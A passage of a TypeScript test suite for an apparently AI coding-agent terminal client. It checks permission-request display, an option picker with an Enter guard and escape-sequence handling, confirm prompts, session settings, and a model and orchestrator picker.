    const ac = new AbortController();

    const pending = broker.handleRequest(
      {
        sessionId: sid("s-perm"),
        toolCall: {
          toolCallId: "tc-perm-huge",
          name: "run_command",
          title: "Run huge command",
          rawInput: { CommandLine: hugeCommand },
          content: [{ type: "content", content: { type: "text", text: hugeContent } }],
        },
        options: [{ optionId: "once", name: "Allow once", kind: "allow_once" }],
      } as never,
      ac.signal,
    );

    const perm = store.getSession(sid("s-perm"))!.pendingPermission!;
    expect(perm.rawInput).toEqual({ CommandLine: hugeCommand });
    expect(perm.content).toEqual([{ kind: "text", text: hugeContent }]);

    const detailText = buildPermissionDetailLines(perm, 120, "none")
      .map((line) => line.text)
      .join("\n");
    expect(detailText).toContain("MIDDLE_SENTINEL");
    expect(detailText).toContain("CONTENT_SENTINEL");
    expect(detailText).not.toContain(COMMAND_LOSS_TEXT);
    expect(detailText).not.toContain(OUTPUT_LOSS_TEXT);

    ac.abort();
    await pending;
  });
});

describe("AskQuestionPicker", () => {
  const color: AskQuestionItem = { question: "Pick a color", options: ["Red", "Blue", "Green"] };
  const multi: AskQuestionItem = { question: "Pick tags", options: ["A", "B"], is_multi_select: true };

  it.each([
    [
      "single-select submits the plain option text",
      [color],
      [{ sees: ["Pick a color", "Red", "Blue", "Green", "Other"] }, DOWN, ENTER],
      "Blue",
      false,
    ],
    [
      "multi-select toggles with Space; several questions join with newlines",
      [
        { question: "Select colors", options: ["Red", "Green", "Blue"], is_multi_select: true },
        { question: "Select speed", options: ["Slow", "Fast"] },
      ],
      [" ", DOWN, " ", ENTER, { sees: ["Select speed"], quiet: true }, DOWN, ENTER],
      "Red, Green\nFast",
      false,
    ],
    [
      "Enter on Other starts free text, submitted verbatim",
      [color],
      [DOWN, DOWN, DOWN, ENTER, "Purple", ENTER],
      "Purple",
      false,
    ],
    [
      "typing on the Other row starts editing; Backspace edits",
      [color],
      [DOWN, DOWN, DOWN, "Pinkx", "\x7f", ENTER],
      "Pink",
      false,
    ],
    [
      "↑/↓ leave editing, the typed Other text stays the answer",
      [color],
      [DOWN, DOWN, DOWN, "Teal", UP, DOWN, ENTER],
      "Teal",
      false,
    ],
    [
      "Other ignores SGR mouse bytes and control characters",
      [{ question: "Pick", options: ["Red"] }],
      [DOWN, ENTER, "[<0;10;5M", "\u0007", "yes", ENTER],
      "yes",
      false,
    ],
    [
      "multi-select: Enter on an empty Other starts editing",
      [multi],
      [DOWN, DOWN, ENTER, { quiet: true }, "C", ENTER],
      "C",
      false,
    ],
    [
      "multi-select combines ticked options with Other text",
      [multi],
      [" ", DOWN, DOWN, " ", "C", ENTER],
      "A, C",
      false,
    ],
    ["multi-select with nothing ticked submits nothing", [multi], [ENTER, { quiet: true }], null, false],
    ["final character and Enter together", [color], [DOWN, DOWN, DOWN, "Re", "d" + ENTER], "Red", false],
    ["leave Other and submit together", [color], [DOWN, DOWN, DOWN, "custom", UP + ENTER], "Green", false],
    ["toggle and submit together", [multi], [" " + ENTER], "A", false],
    [
      "batched Back keeps answers aligned",
      [color, multi],
      [ENTER, KITTY_ESC + KITTY_ESC, { sees: ["Pick a color"] }],
      null,
      false,
    ],
    ["Esc dismisses", [color], [ESC], null, true],
    ["Esc dismisses the empty-question prompt", [], [ESC], null, true],
  ] as const)("%s", async (_name, questions, steps, answer, dismissed) => {
    const onSubmit = vi.fn();
    const onDismiss = vi.fn();
    const picker = await mount(
      React.createElement(AskQuestionPicker, {
        questions: questions as unknown as AskQuestionItem[],
        onSubmit,
        onDismiss,
      }),
      [onSubmit, onDismiss],
    );
    for (const step of steps as readonly Step[]) {
      if (typeof step === "string" && step.endsWith(ENTER)) {
        pastEnterGuard();
      }
      await picker.run(step);
    }
    expect(onSubmit.mock.calls).toEqual(answer === null ? [] : [[answer]]);
    expect(onDismiss).toHaveBeenCalledTimes(dismissed ? 1 : 0);
  });

  it("windows options to terminal height and scrolls the focused choice into view", async () => {
    const options = Array.from({ length: 20 }, (_, index) => `Option ${index + 1}`);
    const onSubmit = vi.fn();
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: "Choose an option", options }],
        onSubmit,
        onDismiss: vi.fn(),
      }),
      { columns: 80, rows: 12 },
    );
    try {
      let frame = await waitForFrame(tty.getLastFrame, (value) => value.includes("Option 1"));
      expect(frame.split("\n").length).toBeLessThanOrEqual(12);
      expect(frame).toContain("↓");
      expect(frame).not.toContain("Option 10");

      for (let index = 0; index < 9; index += 1) {
        await act(async () => {
          tty.stdin.write(DOWN);
        });
      }
      frame = await waitForFrame(tty.getLastFrame, (value) => value.includes("❯ 9. Option 10"));
      expect(frame).toContain("↑");
      pastEnterGuard();
      await act(async () => {
        tty.stdin.write(ENTER);
      });
      expect(onSubmit).toHaveBeenCalledWith("Option 10");
    } finally {
      await tty.unmount();
    }
  });

  it("clearOther clears typed Other text through the handle and reports whether it did", async () => {
    const ref = React.createRef<AskQuestionPickerHandle>();
    const picker = await mount(
      React.createElement(AskQuestionPicker, {
        ref,
        questions: [{ question: "Pick", options: ["Red"] }],
        onSubmit: vi.fn(),
        onDismiss: vi.fn(),
      }),
    );
    expect(ref.current?.clearOther()).toBe(false);
    await picker.run(DOWN, "hello", { sees: ["hello"] });
    let cleared = false;
    await act(async () => {
      cleared = ref.current!.clearOther();
    });
    expect(cleared).toBe(true);
    await picker.run({ lacks: ["hello"] });
    expect(ref.current?.clearOther()).toBe(false);
  });

  it("supports 1-9 hotkeys respecting guard, Other editing, multi-select toggle, and window offset", async () => {
    vi.useFakeTimers({ toFake: ["performance"] });
    const onSubmit = vi.fn();
    const onDismiss = vi.fn();
    const view = await mount(
      React.createElement(AskQuestionPicker, {
        questions: [
          { question: "Pick tags", options: ["Alpha", "Beta"], is_multi_select: true },
          { question: "Pick one", options: ["Red", "Blue"] },
        ],
        onSubmit,
        onDismiss,
      }),
      [onSubmit, onDismiss],
    );
    await view.run({ sees: ["1. [ ] Alpha", "2. [ ] Beta", "3. Other", "1-9"] }, "1", {
      sees: ["1. [ ] Alpha"],
      quiet: true,
    });
    vi.advanceTimersByTime(ASK_QUESTION_ENTER_GUARD_MS);
    for (const ignored of [
      "9",
      "12",
      "\u001b1",
      "\u001b[200~1\u001b[201~",
      "\u001b[49;1:3u",
      "\u001b[49;1:2u",
      "\u001b[49;9u",
      "\u001b[49;17u",
    ]) {
      await view.run(ignored, { sees: ["1. [ ] Alpha"], quiet: true });
    }
    await view.run("1", { sees: ["1. [x] Alpha"], quiet: true });
    await view.run("1", { sees: ["1. [ ] Alpha"], quiet: true });
    await view.run("2", { sees: ["2. [x] Beta"], quiet: true });
    await view.run("3", "12", { sees: ["Other: 12"], quiet: true });
    await view.run(ENTER, { sees: ["Pick one", "1. Red", "2. Blue"], quiet: true });
    vi.advanceTimersByTime(ASK_QUESTION_ENTER_GUARD_MS - 1);
    await view.run("2", { quiet: true });
    vi.advanceTimersByTime(ASK_QUESTION_ENTER_GUARD_MS - 1);
    await view.run("2", { quiet: true });
    vi.advanceTimersByTime(ASK_QUESTION_ENTER_GUARD_MS);
    await view.run("2");
    expect(onSubmit).toHaveBeenCalledTimes(1);
    expect(onSubmit).toHaveBeenCalledWith("Beta, 12\nBlue");
    await view.unmount();

    const windowedSubmit = vi.fn();
    const options = Array.from({ length: 12 }, (_, index) => `Item ${index + 1}`);
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: "Windowed", options }],
        onSubmit: windowedSubmit,
        onDismiss: vi.fn(),
      }),
      { columns: 80, rows: 10 },
    );
    try {
      await waitForFrame(tty.getLastFrame, (value) => value.includes("1. Item 1"));
      for (let i = 0; i < 8; i += 1) {
        await act(async () => {
          tty.stdin.write(DOWN);
        });
      }
      await waitForFrame(tty.getLastFrame, (value) => value.includes("1. Item 3"));
      vi.advanceTimersByTime(ASK_QUESTION_ENTER_GUARD_MS);
      await act(async () => {
        tty.stdin.write("1");
      });
      expect(windowedSubmit).toHaveBeenCalledWith("Item 3");
    } finally {
      await tty.unmount();
    }
  });

  it("guards Enter for 250ms on open, advance, Back, replacement and repeated Enter in one chunk, without resetting on unrelated renders", async () => {
    let now = 10_000;
    const nowSpy = vi.spyOn(performance, "now").mockImplementation(() => now);
    try {
      const onSubmit = vi.fn();
      const onDismiss = vi.fn();
      const questions: AskQuestionItem[] = [
        { question: "First?", options: ["A", "B"] },
        { question: "Second?", options: ["C", "D"] },
      ];
      const picker = await mount(
        React.createElement(AskQuestionPicker, {
          questions,
          onSubmit,
          onDismiss,
        }),
        [onSubmit, onDismiss],
      );

      await picker.run({ sees: ["First?"] }, ENTER, { sees: ["First?"], quiet: true });
      now += 100;
      await picker.run(`${ENTER}${ENTER}`, { sees: ["First?"], quiet: true });
      now += 200;
      await picker.run(DOWN, ENTER, { sees: ["First?"], quiet: true });

      now += ASK_QUESTION_ENTER_GUARD_MS;
      await picker.rerender(
        React.createElement(AskQuestionPicker, {
          questions,
          columns: 90,
          onSubmit,
          onDismiss,
        }),
      );
      await picker.run(`${ENTER}${ENTER}`, { sees: ["Second?"], quiet: true });

      now += 200;
      await picker.run(ENTER, { sees: ["Second?"], quiet: true });
      await picker.run(ESC, { sees: ["First?"], quiet: true });

      await picker.run(ENTER, { sees: ["First?"], quiet: true });
      now += 200;
      await picker.run(ENTER, { sees: ["First?"], quiet: true });
      now += ASK_QUESTION_ENTER_GUARD_MS;
      await picker.run(ENTER, { sees: ["Second?"], quiet: true });

      now += ASK_QUESTION_ENTER_GUARD_MS;
      const replacement: AskQuestionItem[] = [{ question: "Replaced?", options: ["X", "Y"] }];
      await picker.rerender(
        React.createElement(AskQuestionPicker, {
          questions: replacement,
          columns: 90,
          onSubmit,
          onDismiss,
        }),
      );
      await picker.run({ sees: ["Replaced?"] }, ENTER, { quiet: true });
      now += ASK_QUESTION_ENTER_GUARD_MS - 1;
      await picker.run(ENTER, { quiet: true });
      now += ASK_QUESTION_ENTER_GUARD_MS;
      await picker.run(`${ENTER}${ENTER}`);
      expect(onSubmit.mock.calls).toEqual([["X"]]);
      expect(onDismiss).not.toHaveBeenCalled();
    } finally {
      nowSpy.mockRestore();
    }
  });

  it("preserves navigation, multiselect, Other editing and Esc during the Enter guard", async () => {
    let now = 20_000;
    const nowSpy = vi.spyOn(performance, "now").mockImplementation(() => now);
    try {
      const onSubmit = vi.fn();
      const onDismiss = vi.fn();
      const picker = await mount(
        React.createElement(AskQuestionPicker, {
          questions: [multi],
          onSubmit,
          onDismiss,
        }),
        [onSubmit, onDismiss],
      );

      await picker.run(" ", DOWN, " ", DOWN, "Z", "\x7f", "C", ESC, {
        sees: ["[x] A", "[x] B", "Other: C"],
        quiet: true,
      });
      await picker.run(ENTER, { quiet: true });
      now += ASK_QUESTION_ENTER_GUARD_MS;
      await picker.run("\u001b[13;1:2u", { sees: ["[x] A", "[x] B", "Other: C"], quiet: true });
      await picker.run("\u001b[1;1:2A", "\u001b[32;1:2u", { sees: ["[x] B"], quiet: true });
      await picker.run("\u001b[1;1:2B", "\u001b[120;1:2u", "\u001b[32;1:2u", "\u001b[121;1:2u", {
        sees: ["Other: Cx y"],
        quiet: true,
      });
      await picker.run(ENTER);
      expect(onSubmit.mock.calls).toEqual([["A, B, Cx y"]]);
      expect(onDismiss).not.toHaveBeenCalled();

      const onDismiss2 = vi.fn();
      const picker2 = await mount(
        React.createElement(AskQuestionPicker, {
          questions: [color],
          onSubmit: vi.fn(),
          onDismiss: onDismiss2,
        }),
      );
      await picker2.run(ESC);
      expect(onDismiss2).toHaveBeenCalledTimes(1);
    } finally {
      nowSpy.mockRestore();
    }
  });
});

describe("shared picker primitives", () => {
  it("bounds copy previews to 256 characters without truncating copied text", () => {
    const entry: TranscriptEntry = {
      id: "a1",
      role: "assistant",
      text: "x".repeat(50_000),
      toolCalls: [],
      blocks: [],
    };
    const targets = extractCopyTargets([entry]);
    expect(targets[0]!.preview.length).toBeLessThanOrEqual(256);
    expect(targets[0]!.text).toHaveLength(50_000);
  });

  it.each([
    ["y", false, "confirm"],
    ["Y", false, "confirm"],
    ["n", false, "cancel"],
    ["N", false, "cancel"],
    [ESC, false, "cancel"],
    [ENTER, false, "cancel"],
    [ENTER, true, "confirm"],
    ["y", true, "confirm"],
    ["n", true, "cancel"],
    [ESC, true, "cancel"],
  ] as const)("ConfirmPrompt: %j (focusConfirm %s) -> %s", async (key, focusConfirm, outcome) => {
    const onConfirm = vi.fn();
    const onCancel = vi.fn();
    const prompt = await mount(
      React.createElement(ConfirmPrompt, {
        title: "Log out of agy?",
        detail: "You can log in again later.",
        confirmLabel: "Log out",
        focusConfirm,
        onConfirm,
        onCancel,
      }),
    );
    await prompt.run({ sees: ["Log out of agy?"] }, key);
    expect(onConfirm).toHaveBeenCalledTimes(outcome === "confirm" ? 1 : 0);
    expect(onCancel).toHaveBeenCalledTimes(outcome === "cancel" ? 1 : 0);
  });

  it("ConfirmPrompt ignores bracketed paste and Kitty release/repeat/Super/Hyper and resets on instance change", async () => {
    const onConfirm = vi.fn();
    const onCancel = vi.fn();
    const prompt = await mount(
      React.createElement(ConfirmPrompt, {
        title: "Restart agy?",
        confirmLabel: "Restart",
        focusConfirm: true,
        instanceKey: 1,
        onConfirm,
        onCancel,
      }),
      [onConfirm, onCancel],
    );
    await prompt.run(
      { sees: ["Restart agy?"] },
      "\u001b[200~y\u001b[201~",
      "\u001b[200~n\u001b[201~",
      "\u001b[121;1:3u",
      "\u001b[121;1:2u",
      "\u001b[121;9u",
      "\u001b[121;17u",
      "\u001b[13;1:3u",
      "\u001b[13;1:2u",
      "\u001b[13;9u",
      "\u001b[13;17u",
    );
    expect(onConfirm).not.toHaveBeenCalled();
    expect(onCancel).not.toHaveBeenCalled();

    await prompt.run("\u001b[121u\u001b[121u");
    expect(onConfirm).toHaveBeenCalledTimes(1);

    await prompt.rerender(
      React.createElement(ConfirmPrompt, {
        title: "Restart agy?",
        confirmLabel: "Restart",
        focusConfirm: true,
        instanceKey: 2,
        onConfirm,
        onCancel,
      }),
    );
    await prompt.run("n");
    expect(onCancel).toHaveBeenCalledTimes(1);
  });

  it("windowed lists ignore keys while inactive; groupRuns groups adjacent runs only", async () => {
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    function List({ enabled }: { enabled: boolean }): React.JSX.Element {
      useWindowedList({ itemCount: 3, maxVisible: 2, initialIndex: 0, enabled, onSelect, onCancel });
      return React.createElement(React.Fragment);
    }
    const list = await mount(React.createElement(List, { enabled: false }), [onSelect, onCancel]);
    await act(async () => {
      list.instance.stdin.write(DOWN);
      list.instance.stdin.write(ENTER);
      list.instance.stdin.write(ESC);
    });
    await list.run({ quiet: true });
    await list.rerender(React.createElement(List, { enabled: true }));
    await list.run(DOWN, ENTER);
    expect(onSelect).toHaveBeenCalledWith(1);

    expect(
      groupRuns(
        [
          { key: "a", value: 1 },
          { key: "a", value: 2 },
          { key: "b", value: 3 },
          { key: "a", value: 4 },
        ],
        (item) => item.key,
      ),
    ).toEqual([
      {
        key: "a",
        items: [
          { key: "a", value: 1 },
          { key: "a", value: 2 },
        ],
      },
      { key: "b", items: [{ key: "b", value: 3 }] },
      { key: "a", items: [{ key: "a", value: 4 }] },
    ]);
  });
});

describe("new-session settings", () => {
  it("waits for model selection, then applies thought_level and mode concurrently", async () => {
    const configIds: string[] = [];
    let modelRequested = false;
    let releaseModel!: () => void;
    const modelGate = new Promise<void>((resolve) => {
      releaseModel = resolve;
    });
    let releaseEffort!: () => void;
    const effortGate = new Promise<void>((resolve) => {
      releaseEffort = resolve;
    });
    const { server, store, client } = createConnectedClient({
      onSetModel: (message, child) => {
        modelRequested = true;
        void modelGate.then(() => child.respond(message.id!, {}));
      },
      onSetConfigOption: (message, child) => {
        const configId = String(message.params?.configId);
        configIds.push(configId);
        if (configId === "thought_level") {
          void effortGate.then(() => child.respond(message.id!, {}));
        } else {
          child.respond(message.id!, {});
        }
      },
    });

    await client.start();
    let applying: Promise<string[]> | undefined;
    try {
      const sessionId = await client.createSession(absPath("/workspace/app"));
      applying = applySessionSettings(
        client,
        store,
        sessionId,
        { modelId: "claude-opus-5-5", effort: "low", modeId: "plan" },
        { missingModel: "warn" },
      );
      await vi.waitFor(() => expect(modelRequested).toBe(true));
      expect(configIds).toEqual([]);
      releaseModel();
      await vi.waitFor(() => {
        expect(configIds).toEqual(expect.arrayContaining(["thought_level", "mode"]));
      });
    } finally {
      releaseModel();
      releaseEffort();
      await applying;
      await client.stop();
    }
    expect(server.invariantErrors).toEqual([]);
  });

  it("createAndActivateSession activates the new session and reports every refused default in one warning", async () => {
    const client = {
      createSession: vi.fn(async () => sid("s-new")),
      setModel: vi.fn(async () => {
        throw new Error("model down");
      }),
      setConfigOption: vi.fn(async () => {
        throw new Error("mode down");
      }),
    };
    const store = { getSession: vi.fn(() => undefined), setActiveSession: vi.fn() };
    const onWarning = vi.fn();
    await expect(
      createAndActivateSession(client, store, absPath("/w"), { modelId: "m-x", modeId: "plan" }, onWarning),
    ).resolves.toBe("s-new");
    expect(store.setActiveSession).toHaveBeenCalledWith("s-new");
    expect(onWarning).toHaveBeenCalledTimes(1);
    expect(onWarning).toHaveBeenCalledWith(expect.stringMatching(/model down · .*mode down/));
  });

  it("resetCurrentSessionInPlace reconciles replacement role with the cleared session", async () => {
    const { server, store, client } = createConnectedClient(
      {},
      { orchestratorConfig: { ...DEFAULT_ORCHESTRATOR_CONFIG, enabled: true } },
    );
    await client.start();
    try {
      const plainId = await client.createSession(absPath("/workspace/app"));
      store.setSessionRole(plainId, undefined);
      const plainSession = store.getSession(plainId)!;
      expect(plainSession.role).toBeUndefined();

      const replacement = await resetCurrentSessionInPlace(client, store, plainSession);
      expect(store.getSession(replacement.sessionId)?.role).toBeUndefined();
      expect(store.getSessionLocalMeta(replacement.sessionId)?.role).toBeUndefined();
    } finally {
      await client.stop();
    }
    expect(server.invariantErrors).toEqual([]);
  });
});

describe("ModelPicker", () => {
  const orchestratorModels = [
    { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
    { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
    { modelId: "gemini-pro-orchestrator", name: "Orchestrator (Carbon)" },
    { modelId: "gemini-pro-orchestrator-argon", name: "Orchestrator (Argon)" },
  ];
  const CONFIRM = "←/→ choose · Enter select · y/n";
  const OPUS_FOCUSED = "▎ [Op] Claude Opus 5.5";

  function picker(session: SessionState, props: Record<string, unknown> = {}) {
    const onSelect = vi.fn();
    const onSelectCustomOrchestrator = vi.fn();
    const onClose = vi.fn();
    const element = React.createElement(ModelPicker, {
      session,
      hasHistory: false,
      onSelect,
      onSelectCustomOrchestrator,
      onClose,
      ...props,
    });
    return {
      element,
      onSelect,
      onSelectCustomOrchestrator,
      onClose,
      callbacks: [onSelect, onSelectCustomOrchestrator, onClose],
    };
  }

  it.each<
    readonly [
      string,
      string,
      boolean,
      readonly Step[],
      readonly [string, string] | null,
      Partial<SessionState> | undefined,
    ]
  >([
    [
      "Helium offers all four levels and selects xhigh",
      "medium",
      false,
      [DOWN, DOWN, { sees: ["[He] Gemini Helium", "low", "medium", "high", "xhigh"] }, RIGHT, RIGHT, RIGHT, ENTER],
      ["gemini-helium", "xhigh"],
      undefined,
    ],
    [
      "empty session: a new model is selected at once",
      "high",
      false,
      [DOWN, RIGHT, ENTER],
      ["claude-opus-5-5", "high"],
      undefined,
    ],
    [
      "history, effort-only change on the current model: no confirmation",
      "medium",
      true,
      [RIGHT, ENTER],
      ["gemini-4-neon", "high"],
      undefined,
    ],
    [
      "history, new model: y confirms",
      "high",
      true,
      [DOWN, RIGHT, ENTER, { sees: [/uncached/i, CONFIRM], quiet: true }, "y"],
      ["claude-opus-5-5", "high"],
      undefined,
    ],
    [
      "history, new model: Enter confirms",
      "high",
      true,
      [DOWN, RIGHT, ENTER, { sees: [CONFIRM] }, ENTER],
      ["claude-opus-5-5", "high"],
      undefined,
    ],
    [
      "history, new model: n goes back to the list",
      "high",
      true,
      [DOWN, RIGHT, ENTER, "n", { sees: [OPUS_FOCUSED, "high"], lacks: [CONFIRM] }],
      null,
      undefined,
    ],
    [
      "history, new model: Esc goes back to the list",
      "high",
      true,
      [DOWN, RIGHT, ENTER, ESC, { sees: [OPUS_FOCUSED], lacks: [CONFIRM] }],
      null,
      undefined,
    ],
    [
      "empty modelId renders effort levels and selects updated effort",
      "low",
      false,
      [{ sees: ["Default", "low", "high"], lacks: ["Effort: configured after selecting"] }, RIGHT, ENTER],
      ["", "high"],
      {
        modelId: "",
        availableModels: [{ modelId: "", name: "Default" }],
        availableThoughtLevels: [
          { value: "low", name: "Low" },
          { value: "high", name: "High" },
        ],
      },
    ],
  ])("%s", async (_name, thoughtLevel, hasHistory, steps, selected, sessionOverrides) => {
    const p = picker(modelSession({ modelId: "gemini-4-neon", thoughtLevel, ...sessionOverrides }), { hasHistory });
    const view = await mount(p.element, p.callbacks);
    await view.run(...steps);
    expect(p.onSelect.mock.calls).toEqual(selected ? [[...selected]] : []);
    expect(p.onClose).not.toHaveBeenCalled();
    expect(resolveModelDisplayName("m1", [{ modelId: "m1", name: "Model One" }])).toBe("Model One");
    expect(resolveModelDisplayName("unknown", [])).toBe("unknown");
  });

  it("Orchestrator presets: Enter/→ opens the read-only breakdown, ←/Esc go back, mid-session switches confirm, planner-only active marker, scroll kept", async () => {
    const browse = picker(modelSession({ modelId: "gemini-4-neon", availableModels: orchestratorModels }), {
      onSelectCustomOrchestrator: undefined,
    });
    const view = await mount(browse.element, browse.callbacks);
    await view.run(
      DOWN,
      RIGHT,
      {
        sees: [
          "Orchestrator presets",
          "❯ Neon",
          "Carbon",
          "Argon",
          "Planner:",
          "Gemini 4 Neon",
          "Executor:",
          "Gemini 4 Hydrogen",
          "○ preset",
          "(read-only)",
        ],
        lacks: ["Gemini 4 Carbon"],
      },
      DOWN,
      { sees: ["❯ Carbon", "Gemini 4 Carbon", "Gemini 4 Hydrogen", "● high", "(read-only)"], lacks: ["Gemini 4 Neon"] },
      DOWN,
      { sees: ["❯ Argon", "Gemini 4 Argon", "○ preset"] },
      LEFT,
      { sees: ["Select model", "▎ [OR] Orchestrator"], quiet: true },
      ENTER,
      { sees: ["Orchestrator presets"] },
      ESC,
      { sees: ["Select model", "▎ [OR] Orchestrator"], quiet: true },
    );
    await view.unmount();

    const confirm = picker(modelSession({ modelId: "gemini-4-neon", availableModels: orchestratorModels }), {
      hasHistory: true,
      onSelectCustomOrchestrator: undefined,
    });
    const confirmView = await mount(confirm.element, confirm.callbacks);
    const backInPresets = { sees: ["Orchestrator presets", "❯ Carbon"], quiet: true };
    await confirmView.run(
      DOWN,
      ENTER,
      DOWN,
      ENTER,
      { sees: ["Switch to Orchestrator (Carbon)?", /uncached/i], quiet: true },
      "n",
      backInPresets,
      ENTER,
      { sees: [/uncached/i] },
      ESC,
      backInPresets,
      ENTER,
      "y",
    );
    expect(confirm.onSelect.mock.calls).toEqual([["gemini-pro-orchestrator", undefined]]);
    await confirmView.unmount();

    const orchestratorConfig = {
      ...DEFAULT_ORCHESTRATOR_CONFIG,
      enabled: true,
      planner: { model: "gemini-4-neon", effort: "medium" as const },
      builder: { model: "gemini-4-hydrogen", effort: "medium" as const },
    };
    const baseModels = [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
      { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
    ];
    const lineOf = (frame: string, text: string) => frame.split("\n").find((l) => l.includes(text)) ?? "";
    for (const role of ["planner", undefined] as const) {
      const p = picker(
        modelSession({ modelId: "gemini-4-neon", thoughtLevel: "medium", role, availableModels: baseModels }),
        { orchestratorConfig, columns: 100 },
      );
      const roleView = await mount(p.element);
      const orchLine = lineOf(roleView.frame(), "[OR] Orchestrator");
      const neonLine = lineOf(roleView.frame(), "Gemini 4 Neon");
      if (role === "planner") {
        expect(orchLine).toContain("▎ [OR] Orchestrator");
        expect(orchLine).toContain("● active");
        expect(neonLine).not.toContain("● active");
        await roleView.run(ENTER, { sees: ["Custom Orchestrator", "● active"] });
      } else {
        expect(neonLine).toContain("▎");
        expect(neonLine).toContain("● active");
        expect(orchLine).not.toContain("● active");
        expect(orchLine).not.toContain("(custom)");
        await roleView.run(DOWN, DOWN, ENTER, { sees: ["Custom Orchestrator"], lacks: ["● active"] });
      }
      await roleView.unmount();
    }

    const scroll = picker(
      modelSession({
        modelId: "gemini-4-neon",
        availableModels: [
          { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
          { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
          { modelId: "gemini-pro-orchestrator-argon", name: "Orchestrator (Argon)" },
          { modelId: "gemini-pro-orchestrator", name: "Orchestrator (Carbon)" },
        ],
      }),
      { columns: 100, maxVisibleModels: 2 },
    );
    const scrollView = await mount(scroll.element);
    await scrollView.run(DOWN, ENTER, DOWN, DOWN, UP, { sees: ["❯ Neon", "Argon"], lacks: ["Custom Orchestrator"] });
  });

  describe("Custom Orchestrator", () => {
    const customModels = [
      { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
      { modelId: "gemini-4-carbon", name: "Gemini 4 Carbon" },
      { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
    ];

    it.each([
      ["Enter applies without saving as default", ENTER, false],
      ["s saves the edited setup as default", "s", true],
    ] as const)("%s", async (_label, commitKey, saveAsDefault) => {
      const custom = {
        plannerModelId: "gemini-4-carbon",
        plannerEffort: "high",
        builderModelId: "gemini-4-hydrogen",
        builderEffort: "xhigh",
      };
      const p = picker(
        modelSession({
          modelId: "gemini-4-neon",
          thoughtLevel: "medium",
          availableModels: [...customModels, { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" }],
          availableThoughtLevels: [
            { value: "low", name: "Low" },
            { value: "medium", name: "Medium" },
            { value: "high", name: "High" },
          ],
          modelThoughtLevels: {
            "gemini-4-neon": ["low", "medium", "high"],
            "gemini-4-carbon": ["medium", "high", "xhigh"],
            "gemini-4-hydrogen": ["low", "medium", "xhigh"],
          },
        }),
        { columns: 100 },
      );
      const view = await mount(p.element);
      await view.run(
        DOWN,
        DOWN,
        DOWN,
        ENTER,
        { sees: ["Custom Orchestrator"] },
        ENTER,
        {
          sees: [
            "Custom Orchestrator",
            "Planner",
            "Executor",
            "1 of 3",
            "Effort",
            "Tab model/effort",
            "s save default",
            "[Gemini 4 Neon]",
          ],
        },
        RIGHT,
        { sees: ["[Gemini 4 Carbon]", "2 of 3"] },
        TAB,
        RIGHT,
        { sees: ["[high]"] },
        DOWN,
        RIGHT,
        { sees: [/xhigh/i] },
        "[",
        { sees: [/\[medium\]/i] },
        "]",
        { sees: [/\[xhigh\]/i] },
        commitKey,
      );
      expect(p.onSelectCustomOrchestrator).toHaveBeenLastCalledWith(custom, { saveAsDefault });
      expect(p.onSelectCustomOrchestrator).toHaveBeenCalledTimes(1);
    });

    it("opens Custom directly without built-in presets, applying mid-session without cache confirmation", async () => {
      const mid = picker(
        modelSession({
          modelId: "gemini-4-neon",
          availableModels: customModels,
          modelThoughtLevels: {
            "gemini-4-neon": ["low", "medium", "high"],
            "gemini-4-carbon": ["medium", "high"],
            "gemini-4-hydrogen": ["low", "medium"],
          },
        }),
        { hasHistory: true, columns: 100 },
      );
      const midView = await mount(mid.element, mid.callbacks);
      await midView.run(
        DOWN,
        DOWN,
        DOWN,
        ENTER,
        { sees: ["Planner", "Executor"], lacks: ["Orchestrator presets"] },
        RIGHT,
        ENTER,
      );
      expect(midView.frame()).not.toMatch(/uncached/i);
      expect(mid.onSelectCustomOrchestrator.mock.calls).toEqual([
        [
          {
            plannerModelId: "gemini-4-carbon",
            plannerEffort: "medium",
            builderModelId: "gemini-4-hydrogen",
            builderEffort: "medium",
          },
          { saveAsDefault: false },
        ],
      ]);
    });

    it("summarizes Custom Orchestrator with default Planner/Executor rather than the active preset", async () => {
      const preset = picker(
        modelSession({
          modelId: "gemini-pro-orchestrator-neon",
          availableModels: [
            { modelId: "gemini-4-neon", name: "Gemini 4 Neon" },
            { modelId: "gemini-4-hydrogen", name: "Gemini 4 Hydrogen" },
            { modelId: "gemini-pro-orchestrator-neon", name: "Orchestrator (Neon)" },
          ],
        }),
        { columns: 110 },
      );
      const presetView = await mount(preset.element);
      await presetView.run(ENTER, {
        sees: ["Custom Orchestrator", "Neon → Hydrogen(med)", "● active"],
        lacks: ["Orch·Ne →"],
      });
    });
  });

  it.each([
    [
      "CustomOrchestratorView at 60 columns, with the xhigh executor warning",
      () =>
        React.createElement(CustomOrchestratorView, {
          session: modelSession({
            availableModels: hydrogenModels,
            modelThoughtLevels: {
              "gemini-4-neon": ["low", "medium", "high"],
              "gemini-4-hydrogen": ["low", "medium", "high", "xhigh"],
            },
          }),
          models: hydrogenModels,
          orchestratorConfig: {
            ...DEFAULT_ORCHESTRATOR_CONFIG,
            planner: { model: "gemini-4-neon", effort: "high" },
            builder: { model: "gemini-4-hydrogen", effort: "xhigh" },
          },
          columns: 60,
          maxHeightRows: 7,
          onApply: vi.fn(),
          onBack: vi.fn(),
        }),
      [],
      7,
      ["xhigh on executors"],
    ],
    [
      "Orchestrator presets with a 3-row budget",
      () =>
        React.createElement(ModelPicker, {
          session: modelSession({ modelId: "gemini-4-neon", availableModels: orchestratorModels }),
          hasHistory: false,
          columns: 100,
          maxHeightRows: 3,
          onSelect: vi.fn(),
          onSelectCustomOrchestrator: vi.fn(),
          onClose: vi.fn(),
        }),
      [DOWN, ENTER],
      3,
      [],
    ],
    [
      "the model list with a 4-row budget",
      () =>
        React.createElement(ModelPicker, {
          session: modelSession(),
          hasHistory: false,
          columns: 100,
          maxHeightRows: 4,
          onSelect: vi.fn(),
